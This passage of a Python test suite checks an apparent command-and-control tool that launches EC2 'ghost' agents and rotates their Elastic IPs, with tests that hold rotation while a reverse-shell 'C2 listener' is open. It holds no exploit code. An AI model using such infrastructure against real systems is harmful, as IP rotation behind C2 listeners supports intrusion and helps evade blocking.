      and all("-e GOMEMLIMIT=1024MiB" in k["UserData"] for k in launches))
st, cleared_memory = call(MEMORY, "PUT", {"ghost_memory_limit_mib": None}, token=admin)
check("explicit null restores automatic memory sizing", st == 200
      and cleared_memory.get("ghost_memory_limit_mib", "missing") is None)
check("instances are tagged oddjob=ghost (the IAM terminate condition needs it)",
      all(_tags(k["TagSpecifications"], "instance").get("oddjob") == "ghost" for k in launches))
check("one launch per agent", len(launches) == 2)
check("launch passes an explicit primary interface, deleted on termination",
      all(len(k.get("NetworkInterfaces") or []) == 1
          and k["NetworkInterfaces"][0].get("DeviceIndex") == 0
          and k["NetworkInterfaces"][0].get("DeleteOnTermination") is True
          and k["NetworkInterfaces"][0].get("AssociatePublicIpAddress") is True
          for k in launches), str([k.get("NetworkInterfaces") for k in launches]))
check("...and no top-level SubnetId/SecurityGroupIds beside it (EC2 refuses both)",
      not any("SubnetId" in k or "SecurityGroupIds" in k for k in launches))
check("ENIs are tagged oddjob=ghost at launch",
      all(_tags(k["TagSpecifications"], "network-interface").get("oddjob") == "ghost"
          for k in launches))
check("the fake recorded each Ghost's ENI as DeleteOnTermination",
      all(any(n["iid"] == m[3] and n["dot"] is True
              and n["tags"].get("oddjob") == "ghost" for n in AWS.enis.values())
          for m in made), str(AWS.enis)[:300])
for m in made:
    iid = m[3]
    w = [i for i, c in enumerate(calls) if c[0] == "wait" and iid in c[2]]
    asc = [i for i, c in enumerate(calls) if c[0] == "associate_address" and c[1] == iid]
    check(f"{iid}: waited for `running` before associating",
          w and asc and w[0] < asc[0], f"wait={w} associate={asc}")
waits = [c for c in calls if c[0] == "wait"]
check("the waiter is instance_running, bounded (<= 5 minutes)",
      waits and all(c[1] == "instance_running" and c[3].get("Delay", 0) > 0
                    and 0 < c[3]["Delay"] * c[3].get("MaxAttempts", 10**6) <= 300
                    for c in waits), str(waits[:1]))
allocs = [c[1] for c in calls if c[0] == "allocate_address"]
etags = [_tags(k.get("TagSpecifications"), "elastic-ip") for k in allocs]
check("every Elastic IP is tagged oddjob=ghost at allocation",
      len(etags) == 2 and all(t.get("oddjob") == "ghost" for t in etags), str(etags))
check("...with the agent's id and name",
      sorted((t.get("oddjob:agent-id"), t.get("Name")) for t in etags)
      == sorted((str(m[0]), m[1]) for m in made), str(etags))
check("...and when it was allocated", all(t.get("oddjob:allocated") for t in etags))
check("the instances are running in the fake",
      all(AWS.instances[m[3]]["state"] == "running" for m in made))
check("a pinned AMI skips the lookup",
      "get_parameter" not in names(r["f2"])
      and any(c[0] == "run_instances" and c[1]["ImageId"] == "ami-pinned0001" for c in r["f2"]))
bad = r["bad"]
check("a launch exception leaves an 'error' row, not a missing one",
      len(bad) == 1 and bad[0][0] == "error", str(bad))
check("...with a note saying why", bad and "launch failed" in (bad[0][1] or "")
      and "InsufficientInstanceCapacity" in bad[0][1], str(bad))
check("...and no instance or address", bad and bad[0][2] is None and bad[0][3] is None)
slow = r["slow"]
check("waiter timeout -> 'error' row naming the instance",
      len(slow) == 1 and slow[0][0] == "error" and slow[0][2]
      and "did not reach running" in (slow[0][1] or "")
      and "instance terminated" in (slow[0][1] or ""), str(slow))
check("...the instance was terminated",
      slow and ("terminate_instances", (slow[0][2],)) in r["f5"]
      and AWS.instances[slow[0][2]]["state"] == "shutting-down", str(r["f5"]))
check("...and no address was allocated for it",
      "allocate_address" not in names(r["f5"]) and slow[0][3] is None)
ref = r["refused"]
check("associate refused -> 'error' row with a note",
      len(ref) == 1 and ref[0][0] == "error" and "InvalidInstanceID" in (ref[0][1] or "")
      and "instance terminated" in (ref[0][1] or ""), str(ref))
check("...the instance was terminated (not left running, as on the real run)",
      ref and ("terminate_instances", (ref[0][2],)) in r["f6"]
      and AWS.instances[ref[0][2]]["state"] == "shutting-down", str(r["f6"][-3:]))
check("...and no Elastic IP left behind",
      ref and ref[0][3] is None and r["f6_new_addrs"] == set()
      and "release_address" in names(r["f6"]), str(r["f6_new_addrs"]))
check("...after retrying the associate a bounded number of times",
      names(r["f6"]).count("associate_address") == cloudaws.ASSOCIATE_TRIES)
check("the ceiling raises CloudError", r["ceiling"] and "ceiling" in r["ceiling"], str(r["ceiling"]))
check("...before any provider call", r["f3"] == [], str(r["f3"]))
check("count 0 raises CloudError", r["zero"] is not None)
check("an error row does not count toward the ceiling", r["fill"] == ["running", "running"],
      str(r["fill"]))
check("full is full", r["full"] is not None and "4" in r["full"], str(r["full"]))
FILL_IDS = r["fill_ids"]

st, g = call(ACCT, token=admin)
check("the account reports 4 live instances", (g or {}).get("live_instances") == 4,
      str((g or {}).get("live_instances")))
CLOUD_AID = made[0][0]
OTHER_AID = made[1][0]


async def cycle_section():
    out = {}
    async with SessionLocal() as s:
        _, acct = await _load(s)
        a = await s.get(Agent, CLOUD_AID)
        old_ip, old_alloc, old_at = a.outbound_ip, a.cloud_eip_alloc_id, a.cloud_ip_cycled_at
        f = FakeFleet()
        ip = await cloudaws.cycle_ip(s, a, acct, fleet=f)
        await s.refresh(a)
        out["first"] = {"ret": ip, "old_ip": old_ip, "ip": a.outbound_ip,
                        "cycles": a.cloud_ip_cycles, "state": a.cloud_state,
                        "src": a.outbound_ip_source, "alloc": a.cloud_eip_alloc_id,
                        "old_alloc": old_alloc, "moved": a.cloud_ip_cycled_at > old_at,
                        "calls": list(f.calls), "leaked": a.cloud_eip_leaked,
                        "bound": AWS.addresses.get(a.cloud_eip_alloc_id, {}).get("iid"),
                        "iid": a.cloud_instance_id}
        ip2 = await cloudaws.cycle_ip(s, a, acct, fleet=f)
        await s.refresh(a)
        out["second"] = {"ret": ip2, "cycles": a.cloud_ip_cycles, "calls": list(f.calls)}

        f.ec2.fail["allocate_address"] = FakeClientError("UnauthorizedOperation")
        before = a.outbound_ip
        n_calls = len(f.calls)
        try:
            await cloudaws.cycle_ip(s, a, acct, fleet=f)
            out["fail"] = None
        except cloudaws.CloudError as e:
            await s.refresh(a)
            out["fail"] = {"msg": str(e), "state": a.cloud_state, "note": a.cloud_note,
                           "ip": a.outbound_ip, "before": before,
                           "cycles": a.cloud_ip_cycles,
                           "failures": a.cloud_cycle_failures,
                           "failed_at": a.cloud_cycle_failed_at,
                           "release": "release_address" in names(f.calls[n_calls:])}
        # The next success clears the failure count (checked below).
        f.ec2.fail.pop("allocate_address")

        # EC2 lags: the burned address reads as in use twice, then lets go.
        f = FakeFleet()
        lag_alloc = a.cloud_eip_alloc_id
        f.ec2.release_busy[lag_alloc] = 2
        await cloudaws.cycle_ip(s, a, acct, fleet=f)
        await s.refresh(a)
        out["lag"] = {"gone": lag_alloc not in AWS.addresses, "sleeps": list(f.sleeps),
                      "tries": f.calls.count(("release_address", lag_alloc)),
                      "leaked": a.cloud_eip_leaked, "state": a.cloud_state,
                      "failures": a.cloud_cycle_failures,
                      "failed_at": a.cloud_cycle_failed_at}

        # ...and one that never lets go is recorded, not dropped.
        f = FakeFleet()
        stuck = a.cloud_eip_alloc_id
        f.ec2.release_stuck.add(stuck)
        AWS_STUCK.add(stuck)
        ip3 = await cloudaws.cycle_ip(s, a, acct, fleet=f)
        await s.refresh(a)
        out["stuck"] = {"alloc": stuck, "leaked": a.cloud_eip_leaked, "note": a.cloud_note,
                        "state": a.cloud_state, "ip": a.outbound_ip, "ret": ip3,
                        "tries": f.calls.count(("release_address", stuck)),
                        "still": stuck in AWS.addresses}

        bare = Agent(project_id=acct.project_id, name="bare-cloudtest",
                     cloud_account_id=acct.id)
        try:
            await cloudaws.cycle_ip(s, bare, acct, fleet=FakeFleet())
            out["bare"] = None
        except cloudaws.CloudError as e:
            out["bare"] = str(e)

        # fleet_for refuses an account whose secret it cannot open,
        # before boto3 is ever imported.
        for label, sealed in (("none", None),
                              ("foreign", agentcrypto.seal(os.urandom(32), b"k",
                                                           b"cloud-credential"))):
            ghost_acct = CloudAccount(project_id=acct.project_id, provider="aws",
                                      access_key_id="AKID-X", secret_key_sealed=sealed,
                                      region="us-east-1")
            try:
                cloudaws.fleet_for(ghost_acct)
                out[f"ff_{label}"] = None
            except cloudaws.CloudError as e:
                out[f"ff_{label}"] = str(e)
    return out


AWS_STUCK = set()      # addresses the cycle test leaves refusing release
r = asyncio.run(cycle_section())
f1 = r["first"]
check("cycle_ip returns the new address", f1["ret"] == f1["ip"])
check("outbound_ip changed", f1["ip"] != f1["old_ip"], f"{f1['old_ip']} -> {f1['ip']}")
check("cloud_ip_cycles incremented to 1", f1["cycles"] == 1, str(f1["cycles"]))
check("state back to running, source cloud-cycle",
      f1["state"] == "running" and f1["src"] == "cloud-cycle")
check("the new address is bound to the same instance", f1["bound"] == f1["iid"])
check("the old allocation was released",
      ("release_address", f1["old_alloc"]) in f1["calls"]
      and f1["old_alloc"] not in AWS.addresses, str(f1["calls"]))
check("...and nothing recorded as leaked", f1["leaked"] is None)
check("new allocation recorded", f1["alloc"] != f1["old_alloc"])
check("cloud_ip_cycled_at moved forward", f1["moved"])
check("a second cycle increments again", r["second"]["cycles"] == 2)
rel = [c[1] for c in r["second"]["calls"] if c[0] == "release_address"]
check("...and releases the FIRST cycle's allocation, not the original",
      rel and rel[-1] == f1["alloc"], str(rel))
fl = r["fail"]
check("a reassociate failure raises CloudError", fl is not None)
check("...leaves the ghost 'running' (its address is untouched) with a note",
      fl and fl["state"] == "running" and "ip cycle failed" in (fl["note"] or "")
      and "since" in (fl["note"] or ""), str(fl))
check("...counts the failure, for the rotation backoff",
      fl and fl["failures"] == 1 and fl["failed_at"] is not None, str(fl))
check("...and does not change the address or the count",
      fl and fl["ip"] == fl["before"] and fl["cycles"] == 2, str(fl))
check("...a non-quota allocate error does NOT fall back to the swap",
      fl and not fl["release"], str(fl))
lag = r["lag"]
check("release retry: an address EC2 still calls in use is released on a later try",
      lag["gone"] and lag["tries"] == 3 and lag["sleeps"] == [1.0, 2.0]
      and lag["leaked"] is None and lag["state"] == "running", str(lag))
check("a successful cycle resets the failure count", lag["failures"] == 0
      and lag["failed_at"] is None, str(lag))
stk = r["stuck"]
check("a release that never succeeds is bounded",
      stk["tries"] == cloudaws.RELEASE_TRIES, str(stk["tries"]))
check("...the cycle itself still succeeds", stk["state"] == "running" and stk["ret"] == stk["ip"])
check("...and the leaked allocation is recorded on the row",
      stk["leaked"] == stk["alloc"] and stk["still"], str(stk))
check("...and said in the note", stk["alloc"] in (stk["note"] or ""), str(stk["note"]))
check("cycle on a ghost with no instance raises CloudError", r["bare"] is not None)
check("fleet_for with no secret raises CloudError", r["ff_none"] is not None)
check("fleet_for with an unopenable secret raises CloudError", r["ff_foreign"] is not None)
STUCK_CYCLE = stk["alloc"]


# =====================================================================
print("\n== an open C2 listener holds the IP; a closed one releases it ==")


async def listener_hold_section():
    out = {}
    async with SessionLocal() as s:
        _, acct = await _load(s)
        a = await s.get(Agent, CLOUD_AID)
        # No listener yet: the helper says so and a cycle goes through
        # (proven by the earlier cycle checks; here we just assert the
        # starting state before adding one).
        out["none"] = await cloudaws._has_open_listener(s, a.id)
        row = ShellSession(project_id=a.project_id, agent_id=a.id,
                           kind="reverse", state="open",
                           peer="203.0.113.9", listen_port=443)
        s.add(row)
        await s.flush()
        sid = row.id
        await s.commit()
        out["one"] = await cloudaws._has_open_listener(s, a.id)
        out["batch"] = sorted(await cloudaws.agents_with_open_listener(
            s, [a.id, a.id + 100000]))
        out["batch_empty"] = await cloudaws.agents_with_open_listener(s, [])
        # cycle_ip is the hard guard, and it refuses while the listener
        # is open however the cycle was asked for.
        try:
            await cloudaws.cycle_ip(s, a, acct, fleet=FakeFleet())
            out["refused"] = None
        except cloudaws.CloudError as e:
            out["refused"] = str(e)
        # A `pending` listener (port up, nothing dialled home yet) is the
        # window a rotation would ruin, so it counts too.
        (await s.get(ShellSession, sid)).state = "pending"
        await s.commit()
        out["pending"] = await cloudaws._has_open_listener(s, a.id)
        # Close it: the computed hold lifts itself and a cycle succeeds.
        (await s.get(ShellSession, sid)).state = "closed"
        await s.commit()
        out["closed"] = await cloudaws._has_open_listener(s, a.id)
        ip = await cloudaws.cycle_ip(s, a, acct, fleet=FakeFleet())
        await s.refresh(a)
        out["cycled"] = ip == a.outbound_ip and a.cloud_state == "running"
        # Leave CLOUD_AID with no listener so later sections that cycle it
        # (the EIP sweep) are not blocked by this one.
        await s.delete(await s.get(ShellSession, sid))
        await s.commit()
    return out


_lh = asyncio.run(listener_hold_section())
check("no listener: _has_open_listener is False", _lh["none"] is False)
check("an open listener: _has_open_listener is True", _lh["one"] is True)
check("agents_with_open_listener returns only the holding agent",
      _lh["batch"] == [CLOUD_AID], str(_lh["batch"]))
check("agents_with_open_listener on an empty list is empty, no query",
      _lh["batch_empty"] == set())
check("cycle_ip refuses while a C2 listener is open",
      _lh["refused"] is not None and "listener" in (_lh["refused"] or ""),
      str(_lh["refused"]))
check("a pending listener counts as open", _lh["pending"] is True)
check("a closed listener no longer holds the IP", _lh["closed"] is False)
check("...and the cycle then succeeds", _lh["cycled"] is True)


async def terminate_section():
    out = {}
    async with SessionLocal() as s:
        _, acct = await _load(s)
        a = await s.get(Agent, OTHER_AID)
        iid, alloc = a.cloud_instance_id, a.cloud_eip_alloc_id
        f = FakeFleet()
        f.ec2.fail["terminate_instances"] = FakeClientError("UnauthorizedOperation")
        try:
            await cloudaws.terminate(s, a, acct, fleet=f)
            out["fail"] = None
        except cloudaws.CloudError:
            await s.refresh(a)
            out["fail"] = (a.cloud_state, a.cloud_note, a.cloud_eip_alloc_id,
                           AWS.addresses.get(alloc, {}).get("iid"))
        f = FakeFleet()
        enis = [x for x, n in AWS.enis.items() if n["iid"] == iid]
        await cloudaws.terminate(s, a, acct, fleet=f)
        await s.refresh(a)
        out["ok"] = (a.cloud_state, a.cloud_eip_alloc_id, list(f.calls), iid, alloc,
                     a.cloud_eip_leaked, AWS.instances[iid]["state"],
                     alloc in AWS.addresses)
        # The ENI check runs after the request has its answer; wait for it.
        await cloudaws.drain_followups()
        out["eni"] = {"before": enis, "left": [x for x in enis if x in AWS.enis],
                      "state": AWS.instances[iid]["state"], "calls": list(f.calls)}

        # A terminate whose address EC2 will not let go of.
        b = await s.get(Agent, FILL_IDS[0])
        f = FakeFleet()
        f.ec2.release_stuck.add(b.cloud_eip_alloc_id)
        balloc = b.cloud_eip_alloc_id
        await cloudaws.terminate(s, b, acct, fleet=f)
        await s.refresh(b)
        await cloudaws.drain_followups()
        out["leak"] = {"alloc": balloc, "state": b.cloud_state, "leaked": b.cloud_eip_leaked,
                       "note": b.cloud_note, "cur": b.cloud_eip_alloc_id,
                       "sleeps": list(f.sleeps),
                       "tries": f.calls.count(("release_address", balloc))}
        bare = Agent(project_id=acct.project_id, name="bare2")
        f2 = FakeFleet()
        await cloudaws.terminate(s, bare, acct, fleet=f2)
        out["bare"] = f2.calls
    return out


r = asyncio.run(terminate_section())
check("a terminate failure is 'error' with a note, the address kept and still bound",
      r["fail"] and r["fail"][0] == "error" and "terminate failed" in (r["fail"][1] or "")
      and r["fail"][2] and r["fail"][3], str(r["fail"]))
st_, alloc_after, tcalls, iid, alloc, leaked, istate, still = r["ok"]
check("terminate sets 'terminated'", st_ == "terminated", str(st_))
check("...and drops the allocation id", alloc_after is None)
seq = [c for c in names(tcalls) if c in ("terminate_instances", "disassociate_address",
                                         "release_address")]
check("...terminates, THEN disassociates, THEN releases",
      seq == ["terminate_instances", "disassociate_address", "release_address"], str(seq))
check("...the association looked up by allocation id",
      ("describe_addresses", (alloc,), ()) in tcalls, str(tcalls))
check("...the instance is shutting down and the address is gone",
      istate in ("shutting-down", "terminated") and not still, istate)
en = r["eni"]
check("terminate: the instance's ENI was read before terminating",
      len(en["before"]) == 1, str(en))
check("...the follow-up waited (bounded) for `terminated`",
      any(c[0] == "wait" and c[1] == "instance_terminated"
          and 0 < c[3]["Delay"] * c[3]["MaxAttempts"] <= 90 for c in en["calls"])
      and en["state"] == "terminated", str([c for c in en["calls"] if c[0] == "wait"]))
check("...then checked the ENI is gone (DeleteOnTermination took it)",
      en["left"] == [] and "describe_network_interfaces" in names(en["calls"])
      and "delete_network_interface" not in names(en["calls"]), str(en["calls"][-3:]))
check("...nothing leaked", leaked is None)
lk = r["leak"]
check("a terminate whose release keeps failing still terminates",
      lk["state"] == "terminated" and lk["cur"] is None, str(lk))
check("...after a bounded retry with backoff",
      lk["tries"] == cloudaws.RELEASE_TRIES and lk["sleeps"] == [1.0, 2.0, 4.0, 8.0], str(lk))
check("...records the leaked allocation on the row", lk["leaked"] == lk["alloc"], str(lk))
check("...and says so in the note", lk["alloc"] in (lk["note"] or ""), str(lk["note"]))
check("terminate of a non-cloud ghost is a no-op", r["bare"] == [])
st, g = call(ACCT, token=admin)
check("live_instances drops to 2 after two terminates",
      (g or {}).get("live_instances") == 2, str((g or {}).get("live_instances")))
st, gl = call("/api/ghosts?project=CLOUD-1", token=admin)
_rows = gl if isinstance(gl, list) else (gl or {}).get("items") or (gl or {}).get("agents") or []
_leak_row = next((x for x in _rows if x.get("id") == FILL_IDS[0]), None)
check("the ghost list reports the leaked allocation",
      _leak_row is not None and _leak_row.get("cloud_eip_leaked") == [lk["alloc"]],
      str(_leak_row and _leak_row.get("cloud_eip_leaked")))
STUCK_TERM = lk["alloc"]

# =====================================================================
print("\n== the Elastic IP sweep ==")


def _seed(tags, bound_to=None):
    n = AWS.next()
    alloc = f"eipalloc-seed{n:04d}"
    AWS.addresses[alloc] = {"ip": f"198.51.100.{n % 250 + 1}", "assoc": None,
                            "iid": None, "tags": dict(tags)}
    if bound_to:
        AWS.addresses[alloc]["iid"] = bound_to
        AWS.addresses[alloc]["assoc"] = f"eipassoc-seed{n:04d}"
    return alloc


OLD = (datetime.now(UTC) - timedelta(hours=2)).strftime("%Y-%m-%dT%H:%M:%SZ")
NOW = datetime.now(UTC).strftime("%Y-%m-%dT%H:%M:%SZ")
seed = {
    "orphan": _seed({"oddjob": "ghost", "oddjob:allocated": OLD}),
    "orphan_untimed": _seed({"oddjob": "ghost"}),
    "fresh": _seed({"oddjob": "ghost", "oddjob:allocated": NOW}),
    "untagged": _seed({}),
    "foreign": _seed({"oddjob": "other", "oddjob:allocated": OLD}),
    "named_other": _seed({"Name": "someone-elses", "owner": "ghost"}),
    "bound": _seed({"oddjob": "ghost", "oddjob:allocated": OLD},
                   bound_to="i-not-ours-0001"),
}


async def sweep_section():
    out = {}
    async with SessionLocal() as s:
        _, acct = await _load(s)
        live = await s.get(Agent, CLOUD_AID)
        cur = live.cloud_eip_alloc_id
        # Make the live ghost's own address read unassociated (as during a
        # cycle): the sweep must still leave it alone because a row names it.
        AWS.addresses[cur]["tags"]["oddjob:allocated"] = OLD
        saved = (AWS.addresses[cur]["assoc"], AWS.addresses[cur]["iid"])
        AWS.addresses[cur]["assoc"] = AWS.addresses[cur]["iid"] = None

        f = FakeFleet()
        for x in AWS_STUCK | {STUCK_TERM}:
            f.ec2.release_stuck.add(x)
        out["first"] = await cloudaws.sweep_addresses(
            s, acct, fleet_for_region=lambda region: f)
        out["after_first"] = set(AWS.addresses)
        rows = (await s.execute(select(Agent).where(
            Agent.cloud_eip_leaked.is_not(None)))).scalars().all()
        out["leaked_rows_1"] = sorted((a.id, a.cloud_eip_leaked) for a in rows)

        # EC2 relents: the recorded leaks go, and the rows are cleared.
        f2 = FakeFleet()
        out["second"] = await cloudaws.sweep_addresses(
            s, acct, fleet_for_region=lambda region: f2)
        rows = (await s.execute(select(Agent).where(
            Agent.cloud_eip_leaked.is_not(None)))).scalars().all()
        out["leaked_rows_2"] = [(a.id, a.cloud_eip_leaked) for a in rows]
        out["after_second"] = set(AWS.addresses)
        out["cur"] = cur
        AWS.addresses[cur]["assoc"], AWS.addresses[cur]["iid"] = saved

        # And rotation still works after all of it.
        f3 = FakeFleet()
        before = live.outbound_ip
        ip = await cloudaws.cycle_ip(s, live, acct, fleet=f3)
        await s.refresh(live)
        out["rotate"] = (before, ip, live.cloud_state, cur in AWS.addresses,
                         AWS.addresses.get(live.cloud_eip_alloc_id, {}).get("iid")
                         == live.cloud_instance_id)
    return out


r = asyncio.run(sweep_section())
a1 = r["after_first"]
check("sweep releases an old, unassociated, oddjob-tagged orphan",
      seed["orphan"] not in a1 and seed["orphan"] in r["first"]["released"], str(r["first"]))
check("...and one with no allocation time (treated as old)", seed["orphan_untimed"] not in a1)
check("...but not one allocated moments ago (a provision mid-bind)", seed["fresh"] in a1)
check("...nor an untagged address", seed["untagged"] in a1)
check("...nor one tagged oddjob=<something else>", seed["foreign"] in a1)
check("...nor one tagged otherwise", seed["named_other"] in a1)
check("...nor a tagged one that is bound to an instance", seed["bound"] in a1)
check("...nor a live ghost's current address, even unassociated", r["cur"] in a1)
check("a recorded leak EC2 still refuses stays recorded",
      sorted(r["first"]["still_leaked"]) == sorted([STUCK_CYCLE, STUCK_TERM])
      and dict(r["leaked_rows_1"]).get(FILL_IDS[0]) == STUCK_TERM
      and dict(r["leaked_rows_1"]).get(CLOUD_AID) == STUCK_CYCLE,
      f"{r['first']} {r['leaked_rows_1']}")
check("once EC2 lets go, recorded leaks are released",
      STUCK_CYCLE not in r["after_second"] and STUCK_TERM not in r["after_second"]
      and {STUCK_CYCLE, STUCK_TERM} <= set(r["second"]["released"]), str(r["second"]))
check("...and the rows are cleared", r["leaked_rows_2"] == [], str(r["leaked_rows_2"]))
check("the second sweep still leaves every non-orphan alone",
      all(seed[k] in r["after_second"]
          for k in ("fresh", "untagged", "foreign", "named_other", "bound"))
      and r["cur"] in r["after_second"])
before, ip, rst, cur_still, bound = r["rotate"]
check("a rotation cycle after the sweep still works",
      ip and ip != before and rst == "running" and not cur_still and bound, str(r["rotate"]))

# =====================================================================
print("\n== Elastic IP quota: swap, race, serialization, provision, backoff ==")
call("/api/projects", "POST", {"code": "CLOUD-Q", "name": "Quota"}, token=admin)
st, _ = call("/api/ghosts/cloud?project=CLOUD-Q", "PUT",
             {"access_key_id": AKID, "secret_key": SECRET, "max_instances": 10,
              "ghost_image": "example/ghost:test",
              "server_url": "https://oddjob.acme.example"}, token=admin)
check("quota project account saved", st == 200, f"status={st}")
QW = FakeAws(quota=3)          # its own region: three Elastic IPs, no more


def _snap(a):
    return {"id": a.id, "state": a.cloud_state, "alloc": a.cloud_eip_alloc_id,
            "ip": a.outbound_ip, "src": a.outbound_ip_source, "note": a.cloud_note,
            "iid": a.cloud_instance_id, "cycles": a.cloud_ip_cycles,
            "failures": a.cloud_cycle_failures, "failed_at": a.cloud_cycle_failed_at}


async def quota_section():
    out = {}
    async with SessionLocal() as s:
        pr, acct = await _load(s, "CLOUD-Q")
        acct.ami_id = "ami-pinned0001"
        await s.commit()
        # Four ghosts into a quota of three: refused, nothing launched.
        n_rows = (await s.execute(select(func.count()).select_from(Agent))).scalar_one()
        f = FakeFleet(QW)
        try:
            await cloudaws.provision(s, pr, acct, 4,
                                     server_url="https://oddjob.acme.example",
                                     fleet=f)
            out["over"] = None
        except cloudaws.CapacityError as e:
            out["over"] = str(e)
        out["over_calls"] = names(f.calls)
        out["over_rows"] = (await s.execute(
            select(func.count()).select_from(Agent))).scalar_one() - n_rows
        # Three fit exactly.
        f = FakeFleet(QW)
        made = await cloudaws.provision(s, pr, acct, 3,
                                        server_url="https://oddjob.acme.example",
                                        fleet=f)
        out["prov"] = [_snap(a) for a in made]
        out["prov_calls"] = names(f.calls)
        out["prov_addrs"] = len(QW.addresses)
        # ...and then not one more.
        f = FakeFleet(QW)
        try:
            await cloudaws.provision(s, pr, acct, 1, server_url="x", fleet=f)
            out["full"] = None
        except cloudaws.CapacityError as e:
            out["full"] = str(e)
        out["full_calls"] = names(f.calls)

        # A ghost with no Elastic IP of its own -- what a cycle that lost
        # the slot after its release-first swap leaves (see "race" below).
        # Provision no longer makes one, so it is stood up by hand.
        f = FakeFleet(QW)
        iid = f.launch(ami="ami-x", instance_type="t3.small", user_data="",
                       name="cloud-q-d", subnet_id=None, security_group_id=None,
                       key_name=None)
        f.wait_running(iid)
        now = datetime.now(UTC)
        d = Agent(project_id=pr.id, name="cloud-q-d", connection_mode="callback",
                  target_os="linux", status="offline", cloud_account_id=acct.id,
                  cloud_region="us-east-1", cloud_state="running",
                  cloud_instance_id=iid, outbound_ip=f.public_ip(iid),
                  outbound_ip_source="cloud-auto", cloud_ip_cycled_at=now,
                  cloud_note=cloudaws._stamp(cloudaws.NO_EIP_QUOTA, now),
                  **cloudaws._mint_token()[1])
        s.add(d)
        await s.commit()
        ids = [a.id for a in made] + [d.id]
        out["ids"] = ids
        A, B, C, D = ids

        # A cycle at quota: allocate refused, so release first, then allocate.
        a = await s.get(Agent, A)
        old = _snap(a)
        f = FakeFleet(QW)
        ip = await cloudaws.cycle_ip(s, a, acct, fleet=f)
        await s.refresh(a)
        out["swap"] = {"old": old, "new": _snap(a), "ret": ip, "calls": list(f.calls),
                       "addrs": len(QW.addresses),
                       "bound": QW.addresses.get(a.cloud_eip_alloc_id, {}).get("iid"),
                       "old_gone": old["alloc"] not in QW.addresses}

        # The race: B releases its address and someone else takes the slot.
        b = await s.get(Agent, B)
        old_b = _snap(b)
        f = FakeFleet(QW)
        f.ec2.steal_after_release = 1
        try:
            await cloudaws.cycle_ip(s, b, acct, fleet=f)
            out["race_err"] = None
        except cloudaws.CloudError as e:
            out["race_err"] = str(e)
        await s.refresh(b)
        out["race"] = {"old": old_b, "new": _snap(b),
                       "auto": QW.instances[b.cloud_instance_id]["auto_ip"],
                       "old_gone": old_b["alloc"] not in QW.addresses,
                       "terminated": "terminate_instances" in names(f.calls)}

        # The other party lets go; the next cycle allocates afresh.
        for k in [k for k in QW.addresses if k.startswith("eipalloc-other")]:
            del QW.addresses[k]
        f = FakeFleet(QW)
        ip = await cloudaws.cycle_ip(s, b, acct, fleet=f)
        await s.refresh(b)
        out["recover"] = {"new": _snap(b), "ret": ip,
                          "bound": QW.addresses.get(b.cloud_eip_alloc_id, {}).get("iid"),
                          "released": "release_address" in names(f.calls),
                          "addrs": len(QW.addresses)}

        # D (no Elastic IP since provision) cannot get one while the quota is
        # full: each failure is counted, the note is not re-stamped.
        d = await s.get(Agent, D)
        notes, fails = [d.cloud_note], []
        for _ in range(2):
            try:
                await cloudaws.cycle_ip(s, d, acct, fleet=FakeFleet(QW))
            except cloudaws.CloudError:
                pass
            await s.refresh(d)
            notes.append(d.cloud_note)
            fails.append(d.cloud_cycle_failures)
        out["d"] = {"notes": notes, "fails": fails, "snap": _snap(d)}

        # A different failure replaces the note (a new problem gets a new "since").
        fx = FakeFleet(QW)
        fx.ec2.fail["allocate_address"] = FakeClientError("UnauthorizedOperation")
        try:
            await cloudaws.cycle_ip(s, d, acct, fleet=fx)
        except cloudaws.CloudError:
            pass
        await s.refresh(d)
        out["d_other"] = _snap(d)
    return out


r = asyncio.run(quota_section())
check("provision past the free Elastic IPs is refused, naming the room and region",
      r["over"] == "only 3 Elastic IPs available in us-east-1; request fewer "
                   "or raise the quota", str(r["over"]))
check("...before anything was launched or allocated",
      not {"run_instances", "allocate_address", "get_parameter"} & set(r["over_calls"])
      and r["over_rows"] == 0, f"{r['over_calls']} rows={r['over_rows']}")
check("...having read the addresses in use",
      "describe_addresses" in r["over_calls"], str(r["over_calls"]))
pv = r["prov"]
check("provision of exactly the room: all three running, each with an Elastic IP",
      len(pv) == 3 and all(p["state"] == "running" and p["iid"] and p["alloc"]
                           for p in pv), str(pv))
check("...no instance was terminated", "terminate_instances" not in r["prov_calls"],
      str(r["prov_calls"]))
check("...and the quota is exactly full", r["prov_addrs"] == 3, str(r["prov_addrs"]))
check("one more at a full quota is refused with 'only 0'",
      (r["full"] or "").startswith("only 0 Elastic IPs available in us-east-1")
      and "run_instances" not in r["full_calls"], str(r["full"]))
sw = r["swap"]
seq = [c[0] for c in sw["calls"] if c[0] in ("allocate_address", "release_address",
                                              "associate_address")]
check("cycle at quota uses the swap: allocate refused, release, allocate, associate",
      seq == ["allocate_address", "release_address", "allocate_address",
              "associate_address"], str(seq))
check("...the IP changed and the new address is bound to the instance",
      sw["new"]["ip"] != sw["old"]["ip"] and sw["ret"] == sw["new"]["ip"]
      and sw["bound"] == sw["new"]["iid"] and sw["new"]["alloc"] != sw["old"]["alloc"],
      str(sw["new"]))
check("...the old address is gone and nothing leaked (still 3 of 3)",
      sw["old_gone"] and sw["addrs"] == 3, f"{sw['addrs']}")
check("...the row is running, counted, and says it used the swap",
      sw["new"]["state"] == "running" and sw["new"]["cycles"] == 1
      and "swap" in (sw["new"]["note"] or "") and sw["new"]["failures"] == 0, str(sw["new"]))
rc = r["race"]
check("race: a slot lost after the release raises CloudError naming the auto IP",
      r["race_err"] and "could not allocate" in r["race_err"]
      and rc["auto"] in r["race_err"], str(r["race_err"]))
check("...the old address was released (not leaked) and the instance kept",
      rc["old_gone"] and not rc["terminated"] and rc["new"]["state"] == "running", str(rc))
check("...the row records no Elastic IP and the instance's auto-assigned IP",
      rc["new"]["alloc"] is None and rc["new"]["ip"] == rc["auto"]
      and rc["new"]["src"] == "cloud-auto", str(rc["new"]))
check("...flagged 'no Elastic IP: quota exhausted; will retry', failure counted",
      (rc["new"]["note"] or "").startswith(cloudaws.NO_EIP_QUOTA)
      and rc["new"]["failures"] == 1, str(rc["new"]))
st, gl = call("/api/ghosts?project=CLOUD-Q", token=admin)
_rows = gl if isinstance(gl, list) else (gl or {}).get("items") or (gl or {}).get("agents") or []
_rr = next((x for x in _rows if x.get("id") == r["ids"][3]), {})   # D, still none
_ok = [x for x in _rows if x.get("id") == r["ids"][0]]
check("the ghost list reports no EIP: cloud_has_eip false, the failure count",
      _rr.get("cloud_has_eip") is False and _rr.get("cloud_cycle_failures") == 3
      and _rr.get("cloud_cycle_failed_at"), str({k: v for k, v in _rr.items()
                                                  if k.startswith("cloud_")}))
